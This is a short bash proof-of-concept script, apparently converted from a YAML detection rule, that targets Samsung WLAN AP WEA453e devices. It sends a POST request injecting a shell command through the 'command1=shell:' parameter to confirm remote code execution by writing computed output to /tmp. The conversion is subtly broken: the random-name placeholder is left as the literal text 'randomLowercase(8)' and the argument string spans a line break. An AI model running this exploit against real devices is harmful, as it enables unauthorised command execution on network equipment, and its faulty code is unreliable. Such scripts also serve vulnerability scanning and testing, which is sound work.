#!/bin/bash
# Converted from pocs\samsung-wlan-ap-wea453e-rce.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r2=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r3="randomLowercase(8)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/(download)/tmp/$r3.txt" "command1=shell:expr $r1 %2b $r2 | dd of=/tmp/$r3.txt
"
